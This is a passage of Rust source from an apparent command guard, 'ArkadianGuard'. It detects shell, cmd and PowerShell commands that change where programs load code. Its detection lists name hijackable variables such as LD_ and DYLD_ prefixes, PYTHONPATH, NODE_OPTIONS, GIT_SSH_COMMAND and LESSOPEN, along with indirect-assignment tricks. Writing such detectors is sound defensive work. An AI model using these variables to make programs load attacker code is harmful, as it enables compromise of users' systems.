    (!text.is_ascii() && text.contains(OPTION_DASHES)).then(|| text.replace(OPTION_DASHES, "-"))
}

const LOCATION_VARIABLES: &[&str] = &["home", "userprofile", "git_dir", "cdpath"];

const SCRIPT_VARIABLES: &[&str] = &["bash_env", "env", "prompt_command", "zdotdir"];

const ASSIGNING_SIGNS: &[&str] = &["+=", "-=", "*=", "/=", "%=", ".=", "??="];

fn holds_any(text: &str, signs: &[char]) -> bool {
    signs.iter().any(|sign| text.contains(*sign))
}

fn after_leading<'t>(text: &'t str, signs: &[u8]) -> &'t str {
    match text.as_bytes().first() {
        Some(first) if signs.contains(first) => {
            let signs = text.bytes().take_while(|b| signs.contains(b)).count();
            &text[signs..]
        }
        _ => text,
    }
}

fn without_quoting(text: &str) -> String {
    if !holds_any(text, &['"', '\'', '\\', '^', '`']) {
        return text.to_ascii_lowercase();
    }
    text.chars()
        .filter(|c| !matches!(c, '"' | '\'' | '\\' | '^' | '`'))
        .map(|c| c.to_ascii_lowercase())
        .collect()
}

fn bounded_uses<'t>(text: &'t str, name: &'t str) -> impl Iterator<Item = (&'t str, &'t str)> {
    text.match_indices(name).filter_map(move |(at, _)| {
        let before = &text[..at];
        let after = &text[at + name.len()..];
        (!before.ends_with(identifier_char) && !after.starts_with(identifier_char))
            .then_some((before, after))
    })
}

fn assigns_after(after: &str) -> bool {
    let rest = after.trim_start_matches([' ', '\t']);
    (rest.starts_with('=') && !rest.starts_with("=="))
        || ASSIGNING_SIGNS.iter().any(|sign| rest.starts_with(sign))
}

fn sets_a_location(before: &str, after: &str) -> bool {
    if let Some(lead) = before.strip_suffix("env:") {
        if lead.ends_with('$') || lead.ends_with("${") {
            return assigns_after(after.strip_prefix('}').unwrap_or(after));
        }
        return true;
    }
    if before.ends_with("${") {
        return !after.starts_with('}');
    }
    if before.ends_with('$') {
        return assigns_after(after);
    }
    if before.ends_with('%') {
        return !after.starts_with('%');
    }
    !(before.ends_with(['/', '.', '-', '@']) || after.starts_with(['/', '.', '@']))
}

fn sets_a_script_variable(before: &str, after: &str) -> bool {
    if after.starts_with(':') {
        return false;
    }
    if before.ends_with("env:") || before.ends_with(['$', '%']) {
        return sets_a_location(before, after);
    }
    !before.ends_with(['/', '.', '-', '@']) && assigns_after(after)
}

fn changes_where_paths_lead(text: &str) -> Option<&'static str> {
    let clean = without_quoting(text);
    if clean.contains("cdpath") {
        return Some(UNREADABLE_CDPATH);
    }
    if clean.contains("cdable") {
        return Some(UNREADABLE_CDABLE);
    }
    if LOCATION_VARIABLES.iter().any(|name| {
        bounded_uses(&clean, name).any(|(before, after)| sets_a_location(before, after))
    }) {
        return Some(UNREADABLE_LOCATION);
    }
    SCRIPT_VARIABLES
        .iter()
        .any(|name| {
            bounded_uses(&clean, name).any(|(before, after)| sets_a_script_variable(before, after))
        })
        .then_some(UNREADABLE_SCRIPT_VARIABLE)
}

const UNREADABLE_VARIABLE_NAME: &str =
    "sets a variable by a name that is built while it runs, so it may change where its paths lead";
const UNREADABLE_LOADING_VARIABLE: &str =
    "sets a variable that makes programs load code or settings from another place";
const UNREADABLE_COMMAND_VARIABLE: &str =
    "sets a variable that names a command in a form that ArkadianGuard does not read";
const UNREADABLE_SOURCED_FILE: &str = "reads a file into the shell, which may set any variable";
const UNREADABLE_LOADED_CODE: &str =
    "loads a module, a library or a settings file whose name cannot be read";
const UNREADABLE_GIT_SETTINGS: &str =
    "makes git read settings or programs from a place that ArkadianGuard does not read";
const UNREADABLE_SETTING_VARIABLE: &str = "takes a git setting from an environment variable";
const UNREADABLE_LOADED_AMOUNT: &str = "loads more code than ArkadianGuard reads";

const LOADING_VARIABLES: &[&str] = &[
    "appdata",
    "awklibpath",
    "awkpath",
    "bash_loadables_path",
    "bashopts",
    "bat_config_dir",
    "bat_config_path",
    "bun_install",
    "bun_options",
    "bundle_app_config",
    "bundle_gemfile",
    "bundle_path",
    "cargo_home",
    "classpath",
    "corepack_home",
    "dotnet_root",
    "dotnet_startup_hooks",
    "emacsloadpath",
    "exinit",
    "fish_add_path",
    "fish_function_path",
    "fish_user_paths",
    "fpath",
    "fzf_default_opts",
    "fzf_default_opts_file",
    "gconv_path",
    "gem_home",
    "gem_path",
    "gh_config_dir",
    "git_common_dir",
    "git_exec_path",
    "git_template_dir",
    "git_work_tree",
    "gnumakeflags",
    "gnupghome",
    "goflags",
    "groovy_home",
    "gviminit",
    "homedrive",
    "homepath",
    "ipythondir",
    "irbrc",
    "java_home",
    "java_tool_options",
    "jdk_java_options",
    "_java_options",
    "julia_depot_path",
    "julia_load_path",
    "julia_project",
    "lesskey",
    "lesskey_system",
    "lesskeyin",
    "localappdata",
    "makefiles",
    "makeflags",
    "module_path",
    "myvimrc",
    "node_options",
    "node_path",
    "node_repl_external_module",
    "nvim_appname",
    "openssl_conf",
    "openssl_engines",
    "openssl_modules",
    "path",
    "pathext",
    "perl5db",
    "perl5lib",
    "perl5opt",
    "perl5shell",
    "perllib",
    "php_ini_scan_dir",
    "phprc",
    "pip_config_file",
    "programdata",
    "psmodulepath",
    "pytest_addopts",
    "pytest_plugins",
    "pythonbreakpoint",
    "pythonexecutable",
    "pythonhome",
    "pythonpath",
    "pythonplatlibdir",
    "pythonpycacheprefix",
    "pythonstartup",
    "pythonuserbase",
    "pythonwarnings",
    "r_environ",
    "r_environ_user",
    "r_home",
    "r_libs",
    "r_libs_site",
    "r_libs_user",
    "r_profile",
    "r_profile_user",
    "ripgrep_config_path",
    "rubygems_gemdeps",
    "rubylib",
    "rubyopt",
    "rubyshell",
    "rustc_workspace_wrapper",
    "rustc_wrapper",
    "rustup_home",
    "shellopts",
    "systemroot",
    "tar_options",
    "tcllibpath",
    "vim",
    "viminit",
    "vimruntime",
    "windir",
    "yarn_rc_filename",
];

const LOADING_VARIABLE_STARTS: &[&str] = &[
    "bash_func_",
    "cor_profiler",
    "coreclr_profiler",
    "dyld_",
    "git_config",
    "ld_",
    "lua_cpath",
    "lua_init",
    "lua_path",
    "npm_config_",
    "xdg_config",
    "xdg_data",
];

const HARMLESS_LOADING_NAMES: &[&str] = &["git_config_nosystem"];

const EVERYDAY_WORD_VARIABLES: &[&str] = &[
    "path",
    "env",
    "vim",
    "classpath",
    "windir",
    "homepath",
    "browser",
    "editor",
    "pager",
    "shell",
    "visual",
];

const COMMAND_VARIABLES: &[&str] = &[
    "bat_pager",
    "browser",
    "comspec",
    "cvs_rsh",
    "delta_pager",
    "editor",
    "fzf_default_command",
    "gh_browser",
    "gh_editor",
    "gh_pager",
    "git_askpass",
    "git_editor",
    "git_external_diff",
    "git_pager",
    "git_proxy_command",
    "git_sequence_editor",
    "git_ssh",
    "git_ssh_command",
    "lessclose",
    "lessopen",
    "manpager",
    "pager",
    "rsync_rsh",
    "shell",
    "ssh_askpass",
    "sudo_askpass",
    "sudo_editor",
    "svn_editor",
    "svn_ssh",
    "systemd_editor",
    "systemd_pager",
    "visual",
];

fn is_loading_variable(lower: &str) -> bool {
    !HARMLESS_LOADING_NAMES.contains(&lower)
        && (LOADING_VARIABLES.contains(&lower)
            || LOADING_VARIABLE_STARTS
                .iter()
                .any(|start| lower.starts_with(start)))
}

fn is_guarded_variable(lower: &str) -> bool {
    LOCATION_VARIABLES.contains(&lower)
        || SCRIPT_VARIABLES.contains(&lower)
        || COMMAND_VARIABLES.contains(&lower)
        || is_loading_variable(lower)
}

const SHORTEST_GUARDED_NAME: usize = 3;

const LINE_JOINTS: &[&str] = &["\\\r\n", "\\\n", "^\r\n", "^\n"];

fn with_joined_lines(text: &str) -> Option<String> {
    LINE_JOINTS
        .iter()
        .any(|joint| text.contains(joint))
        .then(|| {
            LINE_JOINTS
                .iter()
                .fold(text.to_owned(), |out, joint| out.replace(joint, ""))
        })
}

fn without_quotes_only(text: &str) -> String {
    if !holds_any(text, &['"', '\'', '\\', '^']) {
        return text.to_owned();
    }
    text.chars()
        .filter(|c| !matches!(c, '"' | '\'' | '\\' | '^'))
        .collect()
}

fn names_another_shell(lower: &str) -> bool {
    names_powershell(lower)
        || ["cmd", "zsh", "csh", "ksh", "fish"]
            .iter()
            .any(|name| lower.contains(name))
}

fn sets_through_indirection(clean: &str) -> bool {
    clean.contains("::=")
        || clean.match_indices("${!").any(|(at, _)| {
            clean[at..]
                .split(['}', '\n', ';'])
                .next()
                .is_some_and(|inside| inside.contains('='))
        })
}

fn assigns_an_element(after: &str) -> bool {
    after.starts_with('[')
        && after
            .split(char::is_whitespace)
            .next()
            .is_some_and(|word| word.contains("]=") || word.contains("]+="))
}

fn assigns_in_a_list(after: &str) -> bool {
    let rest = after.trim_start_matches([' ', '\t', ')', '}']);
    assigns_after(rest)
        || (rest.starts_with(',')
            && rest
                .split([';', '|', '&', '\n', '\r'])
                .next()
                .is_some_and(|statement| statement.contains('=')))
}

const WORKING_FOLDER_VARIABLES: &[&str] = &["pwd", "oldpwd"];

fn names_only_the_working_folder(value: &str) -> bool {
    let mut scan = WorkingFolderScan::default();
    let used = match working_folder_length(value, 0, true, true, &mut scan) {
        Some((used, 0)) => used,
        Some(_) => return false,
        None if value.starts_with("./") => 2,
        None => return false,
    };
    value[used..]
        .chars()
        .next()
        .is_none_or(|c| c.is_whitespace() || matches!(c, ';' | '|' | '&' | ')' | '}'))
}

fn defines_a_function(before: &str, after: &str) -> bool {
    let named = before.ends_with("function:")
        || (before.ends_with(char::is_whitespace) && before.trim_end().ends_with("function"));
    let called = before.ends_with(['.', ':', '$', '>', '-']);
    named
        || (!called
            && after
                .trim_start()
                .strip_prefix('(')
                .is_some_and(|rest| rest.trim_start().starts_with(')')))
}

fn gives_the_working_folder_another_value(clean: &str, lower: &str, powershell: bool) -> bool {
    let read_in_small_letters = clean.contains("$pwd") || clean.contains("${pwd");
    WORKING_FOLDER_VARIABLES.iter().any(|name| {
        bounded_uses(lower, name).any(|(before, after)| {
            let from = before.len();
            let to = from + name.len();
            let written = &clean[from..to];
            if *name == "pwd" && defines_a_function(before, after) {
                return true;
            }
            if before.ends_with(['$', ':', '{']) {
                return powershell && assigns_in_a_list(after);
            }
            if before.ends_with(['%', '-', '/', '.', '@', '?']) {
                return false;
            }
            let value = &clean[to..];
            let value = value.strip_prefix('+').unwrap_or(value);
            let Some(value) = value.strip_prefix('=').filter(|v| !v.starts_with('=')) else {
                return false;
            };
            let read =
                written == name.to_ascii_uppercase() || (written == "pwd" && read_in_small_letters);
            read && !names_only_the_working_folder(value)
        })
    })
}

fn sets_a_known_variable(lower: &str) -> Option<&'static str> {
    let powershell = names_powershell(lower);
    let mut start = 0;
    while let Some(skip) = lower[start..].find(identifier_char) {
        let from = start + skip;
        let length = lower[from..]
            .bytes()
            .take_while(|b| identifier_char(char::from(*b)))
            .count();
        let to = from + length;
        start = to;
        if length < SHORTEST_GUARDED_NAME {
            continue;
        }
        let name = &lower[from..to];
        let (before, after) = (&lower[..from], &lower[to..]);
        if powershell
            && is_guarded_variable(name)
            && before.ends_with(['$', ':', '{'])
            && assigns_in_a_list(after)
        {
            return Some(UNREADABLE_LOCATION);
        }
        if SCRIPT_VARIABLES.contains(&name) && before.ends_with("${") && after.starts_with(":=") {
            return Some(UNREADABLE_SCRIPT_VARIABLE);
        }
        let command = COMMAND_VARIABLES.contains(&name);
        if !command && !is_loading_variable(name) {
            continue;
        }
        let assigns = assigns_after(after) && !after.starts_with([' ', '\t']);
        let found = if before.ends_with("env:") {
            sets_a_location(before, after)
        } else if before.ends_with("${") {
            after.starts_with(":=") || after.starts_with('=')
        } else if before.ends_with(['$', '%']) {
            assigns_after(after)
        } else if before.ends_with(['/', '.', '-', '@']) {
            false
        } else if command {
            (assigns && !after.starts_with('=')) || assigns_an_element(after)
        } else if before.ends_with('!') || EVERYDAY_WORD_VARIABLES.contains(&name) {
            assigns || assigns_an_element(after)
        } else {
            !after.starts_with(['/', '.', '@'])
        };
        if found {
            return Some(if command {
                UNREADABLE_COMMAND_VARIABLE
            } else {
                UNREADABLE_LOADING_VARIABLE
            });
        }
    }
    None
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Setter {
    Declares,
    Exports,
    Reads,
    Unsets,
    Loops,
    Prints,
    PrintsName,
    Waits,
    Env,
    EnvValue,
    Evaluates,
    Sets,
    SetsNext,
    Cmdlet,
}

const LONGEST_GLUED_NAME: usize = 64;

const NAME_SIGNS: &[char] = &['$', '`', '(', '{', '[', '*', '?', '%', '!'];

const POWERSHELL_ITEM_COMMANDS: &[&str] = &[
    "si",
    "ni",
    "sv",
    "nv",
    "sc",
    "ac",
    "set-content",
    "add-content",
    "out-file",
    "tee-object",
    "tee",
    "copy-item",
    "cpi",
    "cp",
    "copy",
    "move-item",
    "mi",
    "mv",
    "move",
    "rename-item",
    "rni",
    "ren",
    "set-itemproperty",
    "sp",
    "new-itemproperty",
];

const POWERSHELL_ALIAS_COMMANDS: &[&str] = &["set-alias", "new-alias", "sal", "nal"];

const POWERSHELL_HIDDEN_SETTERS: &[&str] = &[
    "::(",
    "::$",
    ".getmethod",
    ".sessionstate",
    "-environment ",
    ".environment[",
    ".environment.",
    ".environmentvariables",
    "environment::",
    "new-psdrive",
    "ndr ",
];

fn setter_named(word: &str, powershell: bool, other_shell: bool) -> Option<Setter> {
    Some(match word {
        "integer" | "float" | "private" | "nameref" if other_shell => Setter::Declares,
        "print" | "strftime" if other_shell => Setter::Prints,
        "wait" => Setter::Waits,
        "declare" | "typeset" | "local" => Setter::Declares,
        "export" | "readonly" => Setter::Exports,
        "read" | "mapfile" | "readarray" | "getopts" | "select" | "vared" => Setter::Reads,
        "unset" => Setter::Unsets,
        "for" => Setter::Loops,
        "printf" => Setter::Prints,
        "env" => Setter::Env,
        "eval" => Setter::Evaluates,
        "set" => Setter::Sets,
        "setx" | "setenv" => Setter::SetsNext,
        "set-item" | "new-item" | "set-variable" | "new-variable" => Setter::Cmdlet,
        _ if powershell && POWERSHELL_ITEM_COMMANDS.contains(&word) => Setter::Cmdlet,
        _ => return None,
    })
}

fn name_of(word: &str) -> &str {
    let end = word.find('=').unwrap_or(word.len());
    word[..end].trim_end_matches('+')
}

fn builds_a_name_from_braces(word: &str) -> bool {
    !word.starts_with('-') && word.contains('=') && {
        let name = name_of(word);
        name.find('{').is_some_and(|open| {
            let inside = &name[open..];
            (inside.contains(',') || inside.contains("..")) && inside.contains('}')
        })
    }
}

fn follows_a_command_start(previous: Option<&str>, earlier: Option<&str>) -> bool {
    let Some(previous) = previous else {
        return true;
    };
    let previous = if previous == "--" {
        earlier.unwrap_or_default()
    } else {
        previous
    };
    let lower = previous.to_ascii_lowercase();
    COMMAND_PREFIXES.contains(&lower.as_str())
        || matches!(lower.as_str(), "!" | "trap" | "-command")
        || lower.ends_with(['(', '{', ')'])
        || (previous.starts_with('-')
            && previous.ends_with('c')
            && (!previous.starts_with("--") || lower == "--c" || lower.ends_with("exec")))
        || cmd_runs_script(&lower)
        || is_assignment(previous)
}

fn gives_the_top_to_a_long_option(value: &str) -> bool {
    if !value.contains("--") {
        return false;
    }
    let clean = without_quotes_only(value);
    let mut after_option = false;
    clean
        .split(|c: char| c.is_whitespace() || SHELL_SEPARATORS.contains(&c))
        .filter(|word| !word.is_empty())
        .any(|word| {
            let option = word.starts_with("--") && word.ends_with('c');
            std::mem::replace(&mut after_option, option) && matches!(word, "." | "./" | "./.")
        })
}

struct SetterScan {
    active: Option<Setter>,
    prompts: bool,
    powershell: bool,
    other_shell: bool,
    set_takes_words: bool,
}

impl SetterScan {
    fn guarded(&self, word: &str) -> bool {
        let name = word.trim_matches(['(', ')', '{', '}', ',']);
        let lower = name.to_ascii_lowercase();
        (WORKING_FOLDER_VARIABLES.contains(&lower.as_str())
            && (self.powershell || name == lower.to_ascii_uppercase()))
            || (is_guarded_variable(&lower)
                && (self.other_shell
                    || name != lower
                    || !EVERYDAY_WORD_VARIABLES.contains(&lower.as_str())))
    }

    fn unread_word(&mut self, setter: Setter, word: &str) -> bool {
        let option = word.len() > 1 && word.starts_with(['-', '+']);
        let name = name_of(word);
        let value = &word[name.len()..];
        match setter {
            Setter::Declares => name.contains(NAME_SIGNS),
            Setter::Exports => {
                name.contains(NAME_SIGNS) || has_substitution(value) || has_unknown_variable(value)
            }
            Setter::Reads => {
                self.prompts |= option && word.contains('p');
                word.contains(['$', '`', '(', '{'])
                    || (!self.prompts && word.contains(['*', '?', '[']))
                    || self.guarded(word)
                    || (option
                        && word.len() <= LONGEST_GLUED_NAME
                        && word
                            .match_indices('a')
                            .any(|(at, _)| self.guarded(&word[at + 1..])))
            }
            Setter::Unsets => word.contains(NAME_SIGNS) || word.eq_ignore_ascii_case("path"),
            Setter::Loops => {
                self.active = None;
                self.guarded(word)
            }
            Setter::Prints => {
                let names_next = if self.other_shell {
                    option && word.ends_with(['v', 's'])
                } else {
                    word == "-v"
                };
                self.active = if names_next || word.starts_with('$') {
                    Some(Setter::PrintsName)
                } else {
                    (self.other_shell && option).then_some(Setter::Prints)
                };
                let glued = word.strip_prefix("-v").unwrap_or_default();
                word.starts_with('{') || glued.contains(NAME_SIGNS) || self.guarded(glued)
            }
            Setter::Waits => {
                self.active = option.then(|| {
                    if word.ends_with('p') {
                        Setter::PrintsName
                    } else {
                        Setter::Waits
                    }
                });
                option && word.contains(NAME_SIGNS)
            }
            Setter::PrintsName => {
                self.active = None;
                word.contains(NAME_SIGNS) || self.guarded(word)
            }
            Setter::Env => self.unread_env_word(word, name, value),
            Setter::EnvValue => {
                self.active = Some(Setter::Env);
                word.eq_ignore_ascii_case("path")
            }
            Setter::Evaluates => !option && word.contains('=') && name.contains(NAME_SIGNS),
            Setter::Sets => {
                if option {
                    let letters = &word[1..];
                    return letters.len() <= 8
                        && letters.bytes().all(|b| b.is_ascii_alphabetic())
                        && letters.contains(['a', 'k']);
                }
                if word.starts_with('/') && !word.contains('=') {
                    return false;
                }
                self.active = None;
                word == "keyword"
                    || name.contains(['%', '!'])
                    || ((word.contains('=') || self.set_takes_words) && name.contains(NAME_SIGNS))
                    || (self.set_takes_words && self.guarded(name))
            }
            Setter::SetsNext => {
                if !option && !word.starts_with('/') {
                    self.active = None;
                }
                word.contains(NAME_SIGNS) || self.guarded(word)
            }
            Setter::Cmdlet => {
                word.contains(['$', '`', '(', '{', '[', '*', '?', '@'])
                    || (!option && self.guarded(word))
            }
        }
    }

    fn unread_env_word(&mut self, word: &str, name: &str, value: &str) -> bool {
        if word.len() > 1 && word.starts_with('-') {
            let long = word.trim_start_matches('-');
            let takes_value = if word.starts_with("--") {
                !long.is_empty()
                    && !word.contains('=')
                    && ENV_LONG_WITH_VALUE
                        .iter()
                        .any(|known| *known != "split-string" && known.starts_with(long))
            } else {
                let flags = long.split(['u', 'C', 'S', 'a']).next().unwrap_or_default();
                let split = long[flags.len()..].strip_prefix('S').unwrap_or_default();
                if flags.contains('P') || (split.contains('=') && self.guarded(name_of(split))) {
                    return true;
                }
                long.ends_with(ENV_SHORT_WITH_VALUE) && !long.ends_with('S')
            };
            if takes_value {
                self.active = Some(Setter::EnvValue);
            }
            let unsets_path = value.trim_start_matches('=').eq_ignore_ascii_case("path")
                || (!word.starts_with("--")
                    && long
                        .split_once('u')
                        .is_some_and(|(_, unset)| unset.eq_ignore_ascii_case("path")));
            return unsets_path || (word.contains('=') && name.contains(NAME_SIGNS));
        }
        if !word.contains('=') {
            self.active = None;
            return word.starts_with(['$', '`', '*', '?', '[']);
        }
        name.contains(NAME_SIGNS) || has_substitution(value) || has_unknown_variable(value)
    }

    fn unread_command(&mut self, part: &str) -> Option<&'static str> {
        self.prompts = false;
        let mut setters: Vec<Setter> = Vec::new();
        let mut previous: Option<&str> = None;
        let mut earlier: Option<&str> = None;
        let mut words = part.split_whitespace().peekable();
        while let Some(word) = words.next() {
            if word.len() == 1 && word != "." && setters.is_empty() {
                earlier = previous;
                previous = Some(word);
                continue;
            }
            let bare = word
                .strip_prefix("$(")
                .unwrap_or(word)
                .trim_start_matches(['(', '{', '!', '@', '`']);
            let lower = bare.to_ascii_lowercase();
            if matches!(lower.as_str(), "." | "source")
                && words.peek().is_some()
                && (bare.len() < word.len() || follows_a_command_start(previous, earlier))
            {
                return Some(UNREADABLE_SOURCED_FILE);
            }
            if lower == "allexport" || builds_a_name_from_braces(word) {
                return Some(UNREADABLE_VARIABLE_NAME);
            }
            if lower == "alias"
                && words.peek().is_some_and(|next| next.contains('='))
                && (bare.len() < word.len() || follows_a_command_start(previous, earlier))
            {
                return Some(UNREADABLE_PROGRAM_NAME);
            }
            if lower == "enable"
                && words
                    .peek()
                    .is_some_and(|next| next.starts_with('-') && !next.starts_with("--"))
            {
                return Some(UNREADABLE_LOADED_CODE);
            }
            if self.powershell && POWERSHELL_ALIAS_COMMANDS.contains(&lower.as_str()) {
                return Some(UNREADABLE_BUILT_CODE);
            }
            earlier = previous;
            previous = Some(word);
            let command = lower.rsplit(['=', '/', '!']).next().unwrap_or_default();
            let command = command.strip_suffix(".exe").unwrap_or(command);
            for setter in std::mem::take(&mut setters) {
                self.active = Some(setter);
                if self.unread_word(setter, word) {
                    return Some(UNREADABLE_VARIABLE_NAME);
                }
                setters.extend(self.active);
            }
            if let Some(setter) = setter_named(command, self.powershell, self.other_shell)
                && !setters.contains(&setter)
            {
                setters.push(setter);
            }
        }
        None
    }

    fn cmd_sets_an_unread_name(&mut self, part: &str) -> bool {
        let mut setter = None;
        let mut sets_path = false;
        let mut shows_text = false;
        let mut starts_a_command = true;
        part.split_whitespace().any(|word| {
            self.active = setter;
            let lower = word.trim_start_matches(['(', '@']).to_ascii_lowercase();
            let prompted = lower.strip_prefix("set/").unwrap_or_default();
            let unread = sets_path
                || prompted.contains(['%', '!'])
                || prompted.get(1..).is_some_and(|name| self.guarded(name))
                || setter.is_some_and(|setter| self.unread_word(setter, word));
            sets_path = lower == "path" && !shows_text;
            shows_text = (shows_text && !matches!(lower.as_str(), "do" | "else"))
                || (starts_a_command && matches!(lower.as_str(), "echo" | "set" | "echo."));
            starts_a_command =
                cmd_runs_script(&lower) || matches!(lower.as_str(), "do" | "else" | "call");
            let named = if prompted.is_empty() {
                setter_named(&lower, false, false)
            } else {
                Some(Setter::Sets)
            };
            setter = named
                .filter(|named| matches!(named, Setter::Sets | Setter::SetsNext))
                .or(self.active);
            unread
        })
    }
}

fn powershell_sets_an_unread_name(lower: &str) -> bool {
    let unread_item = lower.match_indices("env:").any(|(at, sign)| {
        let before = &lower[..at];
        if before.ends_with(['$', '{']) || before.ends_with(identifier_char) {
            return false;
        }
        let rest = lower[at + sign.len()..].trim_start_matches(['\\', '/']);
        let length = rest
            .bytes()
            .take_while(|b| identifier_char(char::from(*b)))
            .count();
        let after = rest[length..].trim_start();
        length == 0
            || is_guarded_variable(&rest[..length])
            || rest[length..].starts_with(['$', '{', '(', '*', '?', '[', '%', '`', ','])
            || after.starts_with(['+', ','])
            || after.starts_with("-f ")
            || after.starts_with("-join")
    });
    unread_item
        || POWERSHELL_HIDDEN_SETTERS
            .iter()
            .any(|sign| lower.contains(sign))
}

const ENVIRONMENT_SETTER: &str = "setenvironmentvariable";

fn sets_environment_by_an_unread_name(lower: &str) -> bool {
    lower.match_indices(ENVIRONMENT_SETTER).any(|(at, setter)| {
        let rest = lower[at + setter.len()..].trim_start();
        let Some(rest) = rest.strip_prefix('(') else {
            return true;
        };
        let name = rest.trim_start();
        let length = name
            .bytes()
            .take_while(|b| identifier_char(char::from(*b)))
            .count();
        length == 0
            || !name[length..].trim_start().starts_with(',')
            || is_guarded_variable(&name[..length])
    })
}

const GIT_SETTING_SIGNS: &[&str] = &["include.path", "includeif."];

const REGISTRY_ROOTS: &[&str] = &["hkcu", "hklm", "hkey_"];

fn sets_the_environment_in_the_registry(lower: &str) -> bool {
    lower.contains("environment") && REGISTRY_ROOTS.iter().any(|root| lower.contains(root))
}

fn replaced_by_xargs(text: &str) -> Vec<String> {
    let clean = without_quotes_only(text);
    let mut out = Vec::new();
    let mut follows_xargs = false;
    let mut names_next = false;
    for word in clean.split(|c: char| c.is_whitespace() || matches!(c, '|' | ';' | '&' | '(')) {
        if word.is_empty() {
            continue;
        }
        if out.len() >= MAX_REPLACED_SIGNS {
            break;
        }
        if std::mem::take(&mut names_next) {
            out.push(word.to_owned());
        } else if follows_xargs && word.starts_with('-') {
            let glued = XARGS_REPLACE_OPTIONS
                .iter()
                .find_map(|option| Some(&word[word.find(option)? + option.len()..]));
            match glued {
                Some("") => names_next = !word.ends_with('i'),
                Some(sign) => out.push(sign.to_owned()),
                None => {}
            }
        }
        follows_xargs |= base_program(word) == "xargs";
    }
    out
}

const XARGS_REPLACE_OPTIONS: &[&str] = &["--replace=", "I", "J", "i"];

fn with_input_as_a_variable(text: &str) -> Option<String> {
    if !text.contains("xargs") {
        return None;
    }
    replaced_by_xargs(text)
        .iter()
        .map(|sign| text.replace(sign.as_str(), "${x}"))
        .reduce(|all, one| format!("{all}\n{one}"))
}

fn sets_what_programs_load(text: &str) -> Option<&'static str> {
    let clean = without_quotes_only(text);
    let lower = clean.to_ascii_lowercase();
    let powershell = names_powershell(&lower);
    if sets_through_indirection(&clean)
        || sets_environment_by_an_unread_name(&lower)
        || (powershell && powershell_sets_an_unread_name(&lower))
    {
        return Some(UNREADABLE_VARIABLE_NAME);
    }
    if let Some(why) = sets_a_known_variable(&lower) {
        return Some(why);
    }
    if lower.contains("pwd") && gives_the_working_folder_another_value(&clean, &lower, powershell) {
        return Some(UNREADABLE_WORKING_FOLDER);
    }
    if sets_the_environment_in_the_registry(&lower) {
        return Some(UNREADABLE_LOADING_VARIABLE);
    }
    if GIT_SETTING_SIGNS.iter().any(|sign| lower.contains(sign)) {
        return Some(UNREADABLE_GIT_SETTINGS);
    }
    if lower.contains("--config-env") {
        return Some(UNREADABLE_SETTING_VARIABLE);
    }
    let mut scan = SetterScan {
        active: None,
        prompts: false,
        powershell,
        other_shell: names_another_shell(&lower),
        set_takes_words: powershell
            || ["csh", "zsh", "ksh", "fish"]
                .iter()
                .any(|name| lower.contains(name)),
    };
    if lower.contains("cmd")
        && with_cmd_separators_as_spaces(&clean)
            .as_deref()
            .unwrap_or(&clean)
            .split(['|', '&', '<', '>', '\n', '\r'])
            .any(|part| scan.cmd_sets_an_unread_name(part))
    {
        return Some(UNREADABLE_VARIABLE_NAME);
    }
    clean
        .split([';', '|', '&', '<', '>', '\n', '\r'])
        .find_map(|part| scan.unread_command(part))
}

fn sets_what_programs_load_in_any_reading(value: &str) -> Option<&'static str> {
    let changes: [fn(&str) -> Option<String>; 6] = [
        |text| {
            (!text.is_ascii())
                .then(|| with_plain_dashes(text))
                .flatten()
        },
        with_joined_lines,
        |text| {
            ["$", "`", "(", "%", "~+"]
                .iter()
                .any(|sign| text.contains(sign))
                .then(|| working_folder_as_top(text))
        },
        without_powershell_ticks,
        without_printf_spaces,
        with_input_as_a_variable,
    ];
    let mut read = value.to_owned();
    let mut why = sets_what_programs_load(&read);
    for change in changes {
        if why.is_some() {
            break;
        }
        if let Some(changed) = change(&read).filter(|changed| *changed != read) {
            read = changed;
            why = changes_where_paths_lead(&read).or_else(|| sets_what_programs_load(&read));
        }
    }
    why
}

const PYTHON_NAMES: &[&str] = &["python", "pythonw", "py", "pyw", "pypy"];

const PYTHON_RUNNERS: &[&str] = &["pytest", "coverage", "uv", "ipython", "pdb"];

const PYTHON_SERVERS: &[&str] = &[
    "gunicorn",
    "uvicorn",
    "hypercorn",
    "granian",
    "daphne",
    "waitress-serve",
    "flask",
    "celery",
];

const GIT_PROGRAM_FOLDER_SETTINGS: &[&str] = &["core.hookspath", "init.templatedir"];

const RUBY_NAMES: &[&str] = &["ruby", "irb", "rake", "rspec", "erb"];

const NODE_NAMES: &[&str] = &["node", "nodejs", "bun", "deno", "tsx", "ts-node", "mocha"];

const PYTHON_ENDINGS: &[&str] = &[".py", ".pyc", ".pyw", ".pyd", ".so"];

const TAGGED_PYTHON_ENDING: &str = ".*";

const TAGGED_PYTHON_FILES: &[&str] = &[".pyd", ".so"];

fn tagged_python_place(place: &str) -> Option<String> {
    if !TAGGED_PYTHON_FILES
        .iter()
        .any(|ending| place.ends_with(ending))
    {
        return None;
    }
    let name_at = place.rfind('/').map_or(0, |at| at + 1);
    let stem_end = name_at + place[name_at..].find('.')?;
    Some(format!("{}{TAGGED_PYTHON_ENDING}", &place[..stem_end]))
}

const PYTHON_MODULE_OPTIONS: &[&str] = &["--app", "--module"];

const PYTHON_SETTING_OPTIONS: &[&str] = &[
    "--config",
    "--loader",
    "--worker-class",
    "--logger-class",
    "--pool",
    "--broker-class",
];

const PYTHON_FOLDER_OPTIONS: &[&str] = &["--app-dir", "--pythonpath"];

const SHORTEST_CUT_OPTION: usize = "--app".len();

fn python_option(name: &str) -> Option<Loaded> {
    let cut_or_whole = |known: &&str| {
        *known == name || (name.len() >= SHORTEST_CUT_OPTION && known.starts_with(name))
    };
    [
        (PYTHON_MODULE_OPTIONS, Loaded::AppModule),
        (PYTHON_SETTING_OPTIONS, Loaded::ConfigModule),
        (PYTHON_FOLDER_OPTIONS, Loaded::Folder),
    ]
    .into_iter()
    .find(|(known, _)| known.iter().any(cut_or_whole))
    .map(|(_, kind)| kind)
}

fn python_letter(flags: &str) -> Option<Loaded> {
    match flags.bytes().next()? {
        b'A' => Some(Loaded::AppModule),
        b'c' | b'k' => Some(Loaded::ConfigModule),
        _ => None,
    }
}

const RUBY_ENDINGS: &[&str] = &["", ".rb", ".so", ".dll"];

const NODE_ENDINGS: &[&str] = &["", ".js", ".cjs", ".mjs", ".json", ".node", ".ts"];

const LUA_ENDINGS: &[&str] = &[".lua", "/init.lua", ".dll", ".so"];

const NODE_FILE_OPTIONS: &[&str] = &[
    "--require",
    "--import",
    "--loader",
    "--experimental-loader",
    "--preload",
    "--env-file",
